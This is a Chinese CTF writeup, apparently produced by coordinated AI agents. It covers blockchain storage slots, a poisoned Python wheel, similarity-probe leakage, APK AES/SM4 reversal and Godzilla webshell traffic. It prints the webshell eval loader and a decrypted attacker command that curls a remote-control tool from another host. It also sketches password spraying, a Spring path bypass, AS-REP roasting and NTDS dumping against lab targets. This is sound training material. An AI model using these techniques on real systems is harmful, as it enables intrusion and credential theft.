---
created: 2026-12-10T14:20
updated: 2026-12-10T14:40
title: 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛决赛 WriteUp
permalink: /2026/12/10/Capture_The_Flag_夺旗赛/上海公安学院第四届网络攻防竞赛决赛/
categories:
  - Capture_The_Flag_夺旗赛
tags:
  - CTF
  - 上海公安学院
  - SPC攻防决赛
---

# SPC 第四届学生实战应用能力大赛网络攻防竞赛决赛 WriteUp

## 赛事信息

| 项目 | 内容 |
|---|---|
| 赛事 | 上海公安学院第四届学生实战应用能力大赛网络攻防竞赛（决赛） |
| 时间 | 2026-12-10 14:00–16:00 |
| 形式 | 线上，个人参赛，24 人 |
| 平台 | `http://172.16.94.10` |
| 题目构成 | 6 个页签：Web 2 / ai 2 / crypto 1 / misc 3 / reverse 2 / 区块链 2 |
| 答案格式 | `flag{可见字符串}` |
| 计分 | 动态分，另设一血 +5、二血 +2、三血 +1 |
| 账号 | `guliujia`（顾琉嘉） |

## 战绩

| 题 | 领域 | 分值 | 得分 | 血 |
|---|---|---|---|---|
| 金库的深度 | 区块链 | 200 | +210 | 一血 |
| 区块连连看 | 区块链 | 100 | +105 | 一血 |
| 被调包的依赖 | ai | 400 | +400 | — |
| 会泄密的相似度 | ai | 200 | +202 | 二血 |
| theme（静态编译） | crypto | 400 | +420 | — |
| OhMyGod | misc | 200 | +210 | — |

六个题全部一次提交即正确，没有消耗任何提交次数在错误答案上。

## 战术编排

这次没有一个人从头做到尾，而是「主 agent 调度 + 一题一副 agent」：主 agent 只做四件事——派单、维护记分板、管实例配额、卡点补人，不下场解题；每个 agent 领一题，在自己的浏览器空间里认领、读题、下附件、解题、提交，产物全部落盘成自包含工作包（`README.md` / `challenge.md` / `notes.md` / `pitfalls.md` / `receipt.txt` / `SOLVED.txt` / `writeup-draft-<代号>.md` / `attachments/` / `tools/`）。

认领是原子的：`mkdir challenges/<领域>-第N题`，目录已存在就说明被抢了，立刻换下一题。提交有全局锁 `locks/submit.lock`，因为同一账号并发提交必然有一个被平台 429 拒掉。提交正确后写 `SOLVED.txt`，这是跨 agent 的停止信号，别人看到就停手转写题解。

14:00 开赛，14:05 前 10 个题全部认领完毕，14:07 拿到第一个一血。

## 区块链

### 金库的深度（200PT，一血）

#### 题目信息

决赛赞助商在私有链上部署了一个结算金库合约。审计报告写着：「敏感凭据没有访问控制，但埋得很深。」附件 `167a907516bf446ebb9c588a77546226.zip`，内含三样东西：

- `Vault.sol`：合约源码
- `deployed_runtime.hex`：部署后的 runtime 字节码
- `storage_dump.json`：一次链上存储快照

要求挖出金库最深处的凭据。

#### 存储布局

先读源码。`Vault.sol` 的变量声明顺序直接决定槽位：

| 槽 | 变量 | 类型 |
|---|---|---|
| slot 0 | `unlocked` | `uint256` |
| slot 1 | `owner` | `address` |
| slot 2 | `_gap` | `uint256[1]` |
| slot 3 | `vault` | `mapping(bytes32 => bytes32)` |

`mapping` 不占实际槽位，它的每个条目位置是算出来的：`keccak256(key ‖ slot)`。所以「埋得很深」指的必然是 slot 3 里的某个映射条目。

#### 反汇编 runtime

`deployed_runtime.hex` 只有 65 字节，短得可疑——它不可能是完整可执行代码。反汇编出来是一段意图明确的片段：

```
PUSH32 0x000000000000000000000062656e656174685468655375726661636532303236
PUSH1  0x03
SHA3
SLOAD
RETURN(0x20)
```

那段 `PUSH32` 的尾部是可读 ASCII：

```
62 65 6e 65 61 74 68 54 68 65 53 75 72 66 61 63 65 32 30 32 36
b  e  n  e  a  t  h  T  h  e  S  u  r  f  a  c  e  2  0  2  6
```

也就是注释里说的「部署口令」`beneathTheSurface2026`。紧接着 `PUSH1 0x03` 把这个 32 字节 key 和槽号 3 一起喂给 `SHA3`，再 `SLOAD` 取值、返回 32 字节。

这段字节码在语义上正好是 Solidity 计算映射槽位的那套逻辑：

```
slot = keccak256(bytes32(key) ‖ uint256(3))
```

顺带说一句，这段字节码本身跑不起来（`SHA3` 之前没有 `MSTORE`、`DUP3` 会栈下溢），它的作用就是泄露口令和算法，不要真去部署它。

#### 计算槽号

```python
from Crypto.Hash import keccak

key32 = b"beneathTheSurface2026".rjust(32, b"\x00")
h = keccak.new(digest_bits=256)
h.update(key32 + (3).to_bytes(32, "big"))
print("0x" + h.hexdigest())
```

结果：

```
0x91eb5084bcbf33c3a5aa317e13d276b77fb5adc3a378eb42149c4661e07f8198
```

拿这个值去 `storage_dump.json` 里查，逐字节命中，而且它是整份快照里**唯一一个落在 `0x00–0x2f` 范围之外**的槽号——前 48 个槽是精心布置的诱饵区，真正的条目藏在哈希槽里。

#### 取出凭据

该槽的值：

```
0x666c61677b535430523447335f534c30545f4d34535433525f323032367d0000
```

按字节拆：

```
66 6c 61 67 7b 53 54 30 52 34 47 33 5f 53 4c 30 54 5f 4d 34 53 54 33 52 5f 32 30 32 36 7d 00 00
f  l  a  g  {  S  T  0  R  4  G  3  _  S  L  0  T  _  M  4  S  T  3  R  _  2  0  2  6  }  ␀  ␀
```

末尾两个 `0x00` 是 `bytes32` 的右填充，不属于 flag。

#### Flag

```
flag{ST0R4G3_SL0T_M4ST3R_2026}
```

回执：`恭喜，提交的Flag正确，+210分`。提交时间 14:08:44。

#### 坑

- 快照 `0x00–0x2f` 全是诱饵：slot `0x07` 是 `nice_try_keep_digging`，slot `0x09` 是 `slot3_is_not_enough`。前者钓「直接扫槽」，后者钓「只算 slot 3 本身」——`mapping` 的条目不在 slot 3。
- 槽值尾部的 `0x0000` 是填充，flag 到 `}` 为止。
- runtime 是残缺片段，别浪费时间试图执行或补全它。
- 提交锁会被别的 agent 占用。当时的做法是读 `locks/submit.lock/owner.txt` 看谁占着，轮询到释放再 `mkdir` 原子抢。本次实际等了约 30 秒。

### 区块连连看（100PT，一血）

#### 题目信息

运维从一台宕机的区块链节点里抢救出一份账本导出文件 `blocks.json`。冷启动时索引损坏，12 个区块顺序完全打乱。要求按「每个区块记着前一块的哈希指纹」把链重新串回去，读出账本里藏的消息。

附件 `d1737752fdd54479a8bc9c4b0d118d67.zip`（1288 字节），解包得 `blocks.json`（3209 字节）。

#### 数据观察

顶层结构：

```json
{
  "notice": "某节点冷启动时导出的账本分片，顺序已乱。区块指纹为 sha256(index|prev_hash|nonce|data)。",
  "blocks": [
    {"hash": "...", "prev_hash": "...", "nonce": "...", "data": "..."}
  ]
}
```

`notice` 把指纹算法直接给了：`sha256(index|prev_hash|nonce|data)`。这行是整个题的关键——它同时提供了「怎么串链」和「怎么验证」。

#### 三步还原

1. **找创世块**：`prev_hash` 为 64 个 `0` 的那块就是链头。文件里唯一命中 `473976b3…`。
2. **串链**：下一块满足 `hash == 当前块.prev_hash`，循环下去得到唯一的一条 12 块单链。
3. **校验**：按 `sha256(f"{index}|{prev_hash}|{nonce}|{data}")`（UTF-8，index 从 0 起）重算每块 hash，与存档值比对。12/12 全部一致，说明这份账本没有被篡改，链序可信。

链序（hash 前 8 位）：

```
473976b3 → d3014d62 → 40d92747 → 32eb22ea → cbec4da3 → 30e8b343
→ 65b599d6 → 8725f015 → 4f9b4123 → 72d4c054 → 23bfd639 → ced3fbd2
```

按链序拼接每块的 `data`，末块的 `data` 直接就是 flag。

#### 完整脚本

```python
#!/usr/bin/env python3
"""区块连连看: chain blocks by prev_hash, verify sha256(index|prev_hash|nonce|data), read message."""
import hashlib
import json
import sys


def main(path):
    with open(path, "r", encoding="utf-8") as f:
        doc = json.load(f)
    blocks = doc["blocks"]
    by_prev = {}
    hashes = {}
    for b in blocks:
        hashes[b["hash"]] = b
        by_prev.setdefault(b["prev_hash"], []).append(b)

    zero = "0" * 64
    starts = by_prev.get(zero, [])
    print(f"total blocks: {len(blocks)}")
    print(f"genesis candidates (prev_hash=0): {len(starts)}")
    if not starts:
        print("NO GENESIS FOUND")
        return
    cur = starts[0]
    order = []
    seen = set()
    while cur and cur["hash"] not in seen:
        order.append(cur)
        seen.add(cur["hash"])
        nxt = by_prev.get(cur["hash"], [])
        nxt = [b for b in nxt if b["hash"] not in seen]
        cur = nxt[0] if nxt else None

    print(f"chain length: {len(order)}")
    print("=== ordered data ===")
    msg = ""
    for i, b in enumerate(order):
        msg += b["data"]
        print(f"[{i:02d}] {b['data']}")

    print("\n=== integrity check: sha256(index|prev_hash|nonce|data) ===")
    ok_all = True
    for i, b in enumerate(order):
        payloads = [
            f"{i}|{b['prev_hash']}|{b['nonce']}|{b['data']}",
            f"{i}|{b['prev_hash']}|{b['nonce']}|{b['data']}\n",
        ]
        match = None
        for p in payloads:
            h = hashlib.sha256(p.encode("utf-8")).hexdigest()
            if h == b["hash"]:
                match = p
                break
        status = "OK" if match else "MISMATCH"
        if not match:
            ok_all = False
        print(f"[{i:02d}] stored={b['hash'][:16]}.. {status}")
    print(f"\nall hashes verified: {ok_all}")
    print("\n=== deciphered message ===")
    print(msg)


if __name__ == "__main__":
    main(sys.argv[1])
```

脚本纯标准库（`hashlib` + `json`），并且对「指纹串末尾到底带不带换行」做了双候选匹配——这种题的分隔符细节一旦猜错，全部 MISMATCH，很容易误判成「链序错了」。

#### Flag

```
flag{We1c0me_2_Bl0ck_Ch41n_W0r1d}
```

回执：`恭喜，提交的Flag正确，+105分`（100 基础 + 5 一血）。提交时间 14:07。

#### 坑

- 平台的附件直链必须带 `Authorization: JWT <cr_jwttoken>`，不带就是 403 `AD-002005 无操作权限`，很容易误判成「登录过期」。
- 平台刷新太快会回「请求过于频繁，请稍后重试」，实测等 8 秒 reload 就恢复，不要连续重试。
- `data` 在 JSON 里的出现顺序是乱的，只能靠 `prev_hash` 串；不要按数组下标读。
- 指纹串的分隔符是字面量 `|`，index 从 0 起，不要漏 index、不要改进制。

## ai

### 被调包的依赖（400PT）

#### 题目信息

AI 推理流水线昨夜出现异常流量。某台构建机从第三方镜像源装过分句库 `fastseg_infer==2.3.1`，官方 PyPI 上并不存在这个包。手里只有当时的安装日志和 wheel 本体，要求还原攻击者通过供应链投毒外传的内容。

附件 `243895307017438d9d8b5e83397cb169.zip`（2259 字节）内含：

- `deploy-install.log`（752 字节）
- `fastseg_infer-2.3.1-py3-none-any.whl`（1928 字节）

#### 第一步：只读日志

日志里有四行可疑输出：

```
[fastseg_infer] environment probe ok (python 3.11.4, linux x86_64)
[fastseg_infer] resolving feature gate (net) : 77387beff6ad5f66e3e3e60ee626c3
[fastseg_infer] resolving feature gate (core): c2b8ad5a43763250b0e119a40a8cbcaa
[fastseg_infer] gate synced. enjoy segmentation :)
```

「feature gate」是投毒者包装出来的说法，真正的载荷就是这两串 hex。日志里另有：

```
.whl.sha256: c30b55f37bf647b3196458b9471cfa62
```

32 个 hex，看着像 MD5 形态，是仿冒 pip 输出的诱饵——不参与还原，但它是「这包不是官方产物」的旁证之一。

#### 第二步：静态读 wheel

**不安装、不执行**，直接当 zip 打开。整个包只有 5 个文件，核心是 `fastseg_infer/compat.py`：

```python
_MOD_ = "".join(chr(c) for c in
    [102, 97, 115, 116, 115, 101, 103, 95, 105, 110, 102, 101, 114])
_VER_ = "2." + "3" + ".1"
_GATE_ORDER = ("net", "core")

def _gate_key():
    return hashlib.sha256(("%s|%s" % (_MOD_, _VER_)).encode()).digest()

def sync_feature_gate(tag_hex):
    key = _gate_key()
    raw = bytes.fromhex(tag_hex)
    return bytes(c ^ key[i % len(key)] for i, c in enumerate(raw))
```

三个关键点全部写死在代码里：

1. 模块名和版本用 ord 列表与字符串拼接混淆，展开就是 `fastseg_infer` 和 `2.3.1`；
2. 密钥是 `sha256("fastseg_infer|2.3.1")`，不是日志里那串 sha256；
3. 两段 gate 的拼接顺序由 `_GATE_ORDER = ("net", "core")` 决定，而且**索引必须在同一次调用内连续**。

`__init__.py` 只是普通分句实现；`bootstrap()` 会读 `PKG_TELEMETRY_TAG` 环境变量，是真实恶意行为，别装。

#### 第三步：还原

```python
import hashlib

GATES = {
    "net": "77387beff6ad5f66e3e3e60ee626c3",
    "core": "c2b8ad5a43763250b0e119a40a8cbcaa",
}
GATE_ORDER = ("net", "core")          # 来自 compat.py 的 _GATE_ORDER
MOD = "fastseg_infer"
VER = "2.3.1"

def main():
    key = hashlib.sha256(("%s|%s" % (MOD, VER)).encode()).digest()
    raw = b"".join(bytes.fromhex(GATES[n]) for n in GATE_ORDER)
    plain = bytes(c ^ key[i % len(key)] for i, c in enumerate(raw))
    print("key =", key.hex())
    print("raw =", raw.hex(), "(%d bytes)" % len(raw))
    print("plain =", repr(plain))
    print("flag  =", plain.decode("ascii"))
```

输出：

```
key   = 11541a888dda3755d08fb97ed617b0f2d69c3424295029ef852ad73bebd2d726
raw   = 77387beff6ad5f66e3e3e60ee626c3c2b8ad5a43763250b0e119a40a8cbcaa (31 bytes)
plain = b'flag{wh33l_p01s0n1ng_by_d3s1gn}'
```

#### 自检

- net 段 15 字节单独 XOR 得 `flag{wh33l_p01s`，正好是明文前 15 字节；
- core 段 16 字节接上去，第 31 字节恰好是 `}`；
- 全 31 字节都是可打印 ASCII，长度与 `flag{`…`}` 完全自洽。

三条互相独立的自检都对上，才敢提交。

#### Flag

```
flag{wh33l_p01s0n1ng_by_d3s1gn}
```

平台 UI：ai 页签 `0/2 → 2/2`，题目卡片 `Solved: 1 → 2`，解出者列表出现「顾琉嘉」。服务端复查 `is_solved: true`。提交时间 14:08（比赛计时 01:51）。

#### 坑

- **不能分段 XOR 再拼**：`sync_feature_gate` 的索引在单次调用内从 0 开始，如果先各自 XOR 再拼接，core 段会用错 key 偏移，结果直接是乱码。必须先把两段 hex 拼成 31 字节再一次性 XOR。
- 按「日志出现顺序」拼 net+core 恰好也对，但依据是代码里的 `_GATE_ORDER`，不是巧合。写题解时要说清依据。
- 别安装 wheel，静态读 zip 就够。
- `.whl.sha256` 那串不是密钥。
- `RECORD` 文件里哈希列全空，是手工构造包的特征。

### 会泄密的相似度（200PT，二血）

#### 题目信息

内网知识库平台的「保密分区」曾短暂暴露过一个相似度调试接口。安全组在审计中还原了攻击者的行为：他对保密文档的句向量做了按位逐字符探测，并完整记录了每一次查询的余弦相似度。要求只凭这份探测日志还原保密文档的内容。

附件 `f6c5826b43fe45ada0c519fc4e5fca03.zip` → `audit_log.json`（43888 字节）。

#### 日志结构

```json
{
  "audit_info": {"source": "...", "note": "...", "rounds": 14},
  "similarity_log": [
    {"position": 0, "query_token": "a", "cosine_similarity": 0.71}
  ]
}
```

统计一下：共 504 条，`position` 覆盖 0–13 共 14 个位置，每个位置**恰好 36 条**，`query_token` 集合是 `0-9a-z` 全字母数字表。

也就是说，攻击者对每一个字符位置，把整个 36 字符字母表都问了一遍。

#### 原理

句向量相似度探测的关键性质：当查询字符**等于**保密文档该位置的真实字符时，查询文本与文档的句向量最接近，余弦相似度最高。所以每位取 argmax 就是该位真值。

```python
import json, sys, collections

path = sys.argv[1] if len(sys.argv) > 1 else "audit_log.json"
d = json.load(open(path, encoding="utf-8"))
log = d["similarity_log"]
pos = collections.defaultdict(list)
for e in log:
    pos[e["position"]].append((e["query_token"], e["cosine_similarity"]))

out = []
for p in sorted(pos):
    arr = sorted(pos[p], key=lambda x: -x[1])
    margin = arr[0][1] - arr[1][1]
    out.append(arr[0][0])
    print(f"{p:>3} {arr[0][0]!r} cos={arr[0][1]:.4f} margin={margin:.4f} top3={[t for t,_ in arr[:3]]}")
print("RECOVERED:", "".join(out))
```

#### 结果与置信度

脚本除了 argmax，还打印了「领先幅度」和 top3，用来判断有没有歧义位：

- 每位最高分在 **0.9525–0.9897**；
- 与次高分差距在 **0.1855–0.5493**；
- 没有任何一位是「两个候选差不多」的情况，也没有低分空位。

14 位拼接：`v3ct0rsn1ff1ng`，语义是 `v3ct0r` + `sn1ff1ng`（vector sniffing）。

#### Flag

```
flag{v3ct0rsn1ff1ng}
```

回执：`恭喜，提交的Flag正确，+202分`（二血）。提交时间 14:08。

#### 坑

- `audit_info.note` 写着「攻击持续了 17 轮」，但 `rounds` 字段是 14，实际也只有 14 个 position（0–13）。note 是干扰信息，按 17 去找额外位置会白费功夫。
- 字母表只有 `0-9a-z` 36 个，**没有下划线**。逐位结果里也没有空位，说明保密文本就是 14 个字符，不要臆造分隔符。
- 顺手想到的备选 `flag{v3ct0r_sn1ff1ng}` 是错的，日志支持的是无下划线版本。

## crypto

### theme（400PT）

#### 题目信息

题面只有四个字：**静态编译**。附件 `6f25ac5fe41d4f839915afa316e111e1.zip` → `theme.apk`（9.4 MB）。

APK 内部结构：

- `classes.dex` 4.7 MB
- `lib/x86`、`lib/x86_64`、`lib/arm64-v8a`、`lib/armeabi-v7a` 各有一个 `libtheme.so`（1.1–1.7 MB）

四个架构都带 so、体积又大，说明核心逻辑不在 Java 层——「静态编译」这个提示指的就是 so。

#### 第一步：Java 层拿到硬编码密文

`jadx` 1.5.3 的 `all.jar` 以 CLI 参数运行时会退化成 GUI（弹窗 + 异常栈），改用 dex-tools 的 `baksmali` 反编译。

`MainActivity` 里有两个关键点：

```java
// 硬编码的密文
static String c = "HQ+2LtSK/5ToCRWwAHxxFZq9SiK0Cmh0j7b9fP8lvTY/20qzFry3Bwt7pp7HcnJ3";

static { System.loadLibrary("theme"); }

// 按钮点击：aaa(input).equals(c) 即正确
native String aaa(String input);
```

密文 68 字符，看着像 Base64，但标准字母表解不出东西——这就是第一个陷阱。

#### 第二步：反汇编 so 找变换链

看 `libtheme.so`（x86_64）的 `Java_com_google_theme_MainActivity_aaa`，三层变换顺序清楚：

1. **AES-128-CBC**
   - EVP 方式调用，`EVP_CipherInit_ex(ctx, EVP_aes_128_cbc, 0, key, iv)`
   - key 从 `.rodata` 的 `0x40420` 取：`e9dcca51974b0c345de65f769717fb04`
   - iv 从 `0x3fc90` 取：`1e766b9a5dcb18f4664db978c494e68d`
2. **SM4-ECB**
   - `EVP_EncryptInit_ex(ctx2, EVP_sm4_ecb, 0, key2)`，nid = 1133
   - key2：`4f68b3f9aaec5870a8698aed45216a8a`
   - **不是 AES**。key 长度、块大小、EVP 调用形式都和 AES-128 一模一样，只有 nid 不同，这是本题最容易错的一步。
3. **自定义 Base64**
   - 编码表映射：`char = 标准字母表[63 - 6bit值]`
   - 也就是每个 6 位值取反后按标准字母表取字符。按标准 Base64 解会得到错误字节。

加密端还有 PKCS7 填充（flag 32 字节正好整块，要补满 16 字节）。

#### 第三步：倒序解密

```python
#!/usr/bin/env python3
"""theme (crypto) solver — SPC 2026 final.

Deps: pycryptodome (AES), cryptography>=? (SM4).
No APK needed: constants extracted from libtheme.so x86_64 JNI aaa().
"""
from Crypto.Cipher import AES
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

CIPHER_B64 = "HQ+2LtSK/5ToCRWwAHxxFZq9SiK0Cmh0j7b9fP8lvTY/20qzFry3Bwt7pp7HcnJ3"
ALPHA = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

KEY_AES = bytes.fromhex("e9dcca51974b0c345de65f769717fb04")
IV_AES = bytes.fromhex("1e766b9a5dcb18f4664db978c494e68d")
KEY_SM4 = bytes.fromhex("4f68b3f9aaec5870a8698aed45216a8a")


def custom_b64_decode(s: str) -> bytes:
    """Native encoder emits ALPHA[63 - sixbits]; invert that."""
    bits = n = 0
    out = bytearray()
    for ch in s:
        if ch == "=":
            continue
        bits = (bits << 6) | (63 - ALPHA.index(ch))
        n += 6
        if n >= 8:
            n -= 8
            out.append((bits >> n) & 0xFF)
    return bytes(out)


def custom_b64_encode(data: bytes) -> str:
    out = []
    bits = n = 0
    for b in data:
        bits = (bits << 8) | b
        n += 8
        while n >= 6:
            n -= 6
            out.append(ALPHA[63 - ((bits >> n) & 0x3F)])
    if n:
        out.append(ALPHA[63 - ((bits << (6 - n)) & 0x3F)])
    return "".join(out)


def main() -> None:
    ct = custom_b64_decode(CIPHER_B64)
    assert len(ct) == 48, len(ct)

    d = Cipher(algorithms.SM4(KEY_SM4), modes.ECB()).decryptor()
    mid = d.update(ct) + d.finalize()

    plain = AES.new(KEY_AES, AES.MODE_CBC, IV_AES).decrypt(mid)
    pad = plain[-1]
    assert 1 <= pad <= 16 and plain.endswith(bytes([pad]) * pad)
    flag = plain[:-pad]
    print(flag.decode())

    # verification: re-encrypt with PKCS7 and compare to the hardcoded string
    padded = flag + bytes([16 - len(flag) % 16]) * (16 - len(flag) % 16)
    c1 = AES.new(KEY_AES, AES.MODE_CBC, IV_AES).encrypt(padded)
    e = Cipher(algorithms.SM4(KEY_SM4), modes.ECB()).encryptor()
    c2 = e.update(c1) + e.finalize()
    print("MATCH:", custom_b64_encode(c2) == CIPHER_B64)


if __name__ == "__main__":
    main()
```

解密链：反自定义 Base64（68 字符 → 48 字节）→ SM4-ECB 解密 → AES-128-CBC 解密 → PKCS7 unpad。

#### 验证

脚本不是只做解密，还做了一次**正向加密回代**：拿解出的明文补 PKCS7、AES 加密、SM4 加密、自定义 Base64 编码，最后与 APK 里那段硬编码串逐字符比对。

```
MATCH: True
```

只有 MATCH 为 True 才说明三层参数（含 key、iv、字母表方向）全部正确，否则就算明文看着像 flag 也可能是巧合。

#### Flag

```
flag{c2b0b13be079ef9cc0d41b85e1}
```

回执：`恭喜，提交的Flag正确，+420分`。crypto 页签 `1/1`。提交时间 14:16。

#### 坑

- 硬编码串是**自定义 Base64**（`ALPHA[63 - 6bit]`），不是标准 Base64。按标准解码得到的是错误的 48 字节，而且不会报错，只会一路错到 AES 里。
- 第二层是 **SM4-ECB**（EVP nid = 1133），不是 AES。参数形态完全一样，只有 nid 能区分。
- 加密端有 PKCS7，解密后必须 unpad，否则 flag 尾部会多出 `0x10`×16。
- `jadx all.jar` 在本机以 CLI 参数运行会退化成 GUI，用 `baksmali` 更稳。
- 附件必须 `page.fetch` + JWT 直链，点下载按钮会触发多文件下载权限气泡，浏览器控制权会被夺走。

## misc

### OhMyGod（200PT）

#### 题目信息

题面描述只有两个字：**哥斯拉**。附件 `22c924c59c144e1a99fc944391d5444a.zip`（61111 字节），解包得 `OhMyGod.pcapng`（151668 字节）和 `任务书.txt`。

任务书原文：

```
任务一：找到hacker下载的远控程序名
任务二：分析hacker拿下的系统版本号

flag{part1_part2}
```

#### 流量概览

pcapng 一共 212 帧，HTTP 部分非常干净：只有攻击者 `10.211.55.2` → 被控主机 `10.211.55.4:80` 对 `/.userinfo.php` 的 POST，共 10 个。

这是典型的 Godzilla（哥斯拉）PHP_XOR_BASE64 webshell 流量。POST body 长这样：

```
rememberMe=eval(base64_decode(strrev(urldecode('...'))));&F2D54F35D994AC5C70AB1C0082DBD092=<payload>
```

两个参数各有用处：

- `rememberMe` 是写死在 shell 里的引导代码，里面能看到 `$pass` 和被混淆的 `$key='230c4e2fea7845c8'`；
- `F2D54F35D994AC5C70AB1C0082DBD092` 才是真正的命令负载。

#### 解密规则

Godzilla 的 `encode($D, $K)` 是自反的，所以加解密用同一段逻辑：

```
明文 = base64_decode(payload) XOR key[(i+1) & 15]
```

请求方向解出明文 PHP；响应方向要先剥掉首尾各 16 字节的 MD5 前后缀，再 base64_decode、同样 XOR，必要时按 `1f 8b` 魔数判断并 gzip 解压。

```python
import subprocess, base64, urllib.parse, gzip

TS = r"D:\CaptureTheFlag\CTFTool\Wireshark\tshark.exe"
pcap = r"...\OhMyGod.pcapng"
KEY = b"230c4e2fea7845c8"

def xor(d, k=KEY):
    out = bytearray(d)
    for i in range(len(out)):
        out[i] ^= k[(i + 1) & 15]
    return bytes(out)

def bodies(flt):
    out = subprocess.run(
        [TS, "-r", pcap, "-Y", flt, "-T", "fields",
         "-e", "frame.number", "-e", "http.file_data"],
        capture_output=True)
    res = []
    for l in out.stdout.decode("utf-8", "replace").splitlines():
        if not l.strip():
            continue
        fr, _, hx = l.partition("\t")
        try:
            res.append((int(fr), bytes.fromhex(hx.strip())))
        except Exception:
            pass
    return res
```

注意下标是 `(i+1) & 15`，不是 `i & 15`——差一位就全乱码。

#### 命令序列还原

按帧号解出 10 条请求，命令序列很清楚：

| 帧 | 内容 |
|---|---|
| 63 | `test` |
| 69 | `g_close` |
| 133 | `getBasicsInfo` |
| 149 | `id` → `uid=33(www-data)` |
| 162 | `ifconfig` → `10.211.55.4` |
| 175 | `pwd` → `/var/www/html` |
| 196 | `curl 10.211.55.3/sunlogin` |

第 196 帧回执是 `curl (7) Failed to connect to 10.211.55.3 port 80`——下载失败了，但**要下载的文件名已经暴露**：`sunlogin`，也就是向日葵远控。

第 133 帧 `getBasicsInfo` 的响应是一份完整的 PHP 环境探测，关键行：

```
OsInfo : Linux 1cePeak 5.18.0-kali5-arm64 #1 SMP Debian 5.18.5-1kali6 (2022-07-07) aarch64
CurrentUser : icepeak
DOCUMENT_ROOT : /var/www/html
PHP_VERSION : 8.1.5
SERVER_SOFTWARE : Apache/2.4.54 (Debian)
```

从 `OsInfo` 取系统版本号：`5.18.0-kali5-arm64`（主机名 `1cePeak`、内核 `5.18.5-1kali6`、架构 `aarch64` 都在这一行里，但任务只问版本号）。

#### Flag

```
flag{sunlogin_5.18.0-kali5-arm64}
```

回执：`恭喜，提交的Flag正确，+210分`。提交时间 14:10。

#### 坑

- Godzilla 的 `encode()` 下标是 `(i+1)&15`，不是 `i&15`。
- 响应必须先剥 MD5 前后缀（首 16 + 尾 16）再做 Base64/XOR，顺序错了全是乱码。
- 响应体常是 gzip，XOR 后按魔数 `1f 8b` 判断是否解压。
- 任务一的答案是 `curl .../sunlogin` 里的**文件名**，不是 webshell 工具名「哥斯拉」，也不是 `b.php` 这种 shell 文件名。
- 版本号只取 `5.18.0-kali5-arm64`，不要把 `#1 SMP Debian 5.18.5-1kali6` 一起塞进去。

## 未解题目与线索

这几题没做出来，但过程有可复用的东西，一并记下来。

### Web · w0rdpr3ss（400PT）

WordPress 7.0.1 / PHP 8.3.32 / nginx，实例 `http://172.16.94.10:53056/`。

已排除：公开内容全扫无 flag；`/flag*`、`/readflag` 软 404；`wp-config.php`、`.bak`、`.log`、`.sql`、`.swp` 全 403；注册关闭、仅 1 个作者；148 条常见口令 × 3 个用户名经 `system.multicall` 全失败；XML-RPC 的 `demo.*` 方法是官方示例。

最强线索：站点注册了自定义 REST 命名空间 `wp-abilities/v1`（Abilities API），只有 `core/get-site-info`、`core/get-environment-info` 两个只读端点，匿名调用 401。判断 flag 在容器环境变量里，靠 `get-environment-info` 读取，卡点必须有登录态。

### Web · 比赛报名平台（400PT）

Spring Boot 3 + Spring Security，实例 `http://172.16.94.10:55749/`。

`/import` 403，`/import/`（带尾斜杠）可以执行，是典型的 Spring Security 路径匹配绕过。能收 xlsx（字段名固定 `file`），但任何合法表格都返回「已录入系统 0 条记录」。`/view` 403，`/login` 无映射，没有可用登录接口。

5000 行耗时从 0.10s 涨到 0.43s，说明行确实被遍历了，怀疑表头 DTO 名不匹配或入库约束失败。下一步是爆破报名表表头、或 xlsx XXE 读 `/flag`。

### misc · EzAD（400PT）

Kerberos / WinRM 流量分析。

已打通：第 8 帧 `Zhao` 无预认证 → AS-REP roast → `hashcat -m 18200` + rockyou 出密码 `mysticsushi`（NT hash `96d6054a267c3e84eec50eb8bbdce834`）→ 用自写纯 Python MD4 调 `winrm_decrypt.py` 解开全部 110 条 5985 消息 → 攻击者执行 `ntdsutil ifm` + `gosecretsdump`，明文得到完整 NTDS 哈希（Administrator `bcc0fed89c17f6f5bbc5adccc885353b`、krbtgt 及全部用户）。另外 SMB3（dialect 0x0300）也用 session key `4f613576454b5a7731504b3447426c59` 解出了 50 帧 atsvc RPC。

卡在最后一步：`flag.zip` 是 store + ZipCrypto，42 字节明文，Zhao/Operator 明文、全部 NTDS 哈希与 AES/DES 键、常见口令都试过，未解开。下一步应该用 bkcrack 已知明文攻击——store 模式只需要 12 字节已知明文，而本场 flag 前缀 `flag{` 是已知的。

### misc · f1ndflag（200PT）

DVWA v1.9 布尔盲注流量：886 组 `POST /store/cookie-input.php` 把 payload 写进 cookie，再由 `GET /store/` 回显。200 + `User ID exists` 为真，404 + `User ID is MISSING` 为假。

按「阈值序列 + 布尔状态码」还原出 users 表：`1337` / `admin` / `flag1` / `gordonb`。`admin` 口令还原为 `5f4dcc3b5aa765d61d8327deb882cf99`，正是 `md5("password")`，方法自校验通过。`flag1` 的口令还原为 `flag{34rdf3f43f4f34`——只有 19 个字符，末尾没有 `}`，第 20 位探测越界返回空串，说明字段确实到第 19 位结束。

这是本场唯一一个有强候选但没提交的题：严格按磁盘证据只能得到 19 字符原值，补 `}` 属于推测，而提交次数限制未知，宁可放过。

## 复盘

六个题全部一次通过，真正拖住进度的不是解题能力，是两处工程细节。

**一、实例状态没有可信来源。** Web 两题都要先起实例。赛后的复核结论是：比赛报名平台的实例**9 秒就起好了**（14:05:24，progress=100，无报错），但当时的 agent 六分钟没落盘，主 agent 从磁盘上完全看不出这一点，误判成「卡在启动」，还多派了一个人去核实。真正缺的不是启动流程，而是「启动结果必须立刻写进 `scene.md`」这条纪律——实例地址、创建耗时、`available=true` 这三样写下来，谁都不用猜。

**二、笔记落盘频率。** 同一个 agent 六分钟没写 `notes.md`，主 agent 只能再派一个人从零读起。后来在派单话术里加了「每 3 分钟至少落一条」，判断卡点才变快——磁盘是唯一可信的进度载体，会话里的输出别人看不到。

另外几条可复用的工程结论：

- **附件一律走 `page.fetch` + JWT 直链**，不点页面上的下载按钮。本场 8 个附件全部走这条路径，没有一个触发浏览器的「下载多个文件」权限气泡，也就没有一次因为权限弹窗被夺走浏览器控制权。
- **提交必须串行**。同账号并发提交实测必然有一个被 429 拒掉，`mkdir locks/submit.lock` 这一把全局锁是必须的。
- **提交前做正向回代验证**。crypto 那题就是用「加密回去和密文逐字节比对」确认参数全对，比人眼看着明文像 flag 可靠得多。
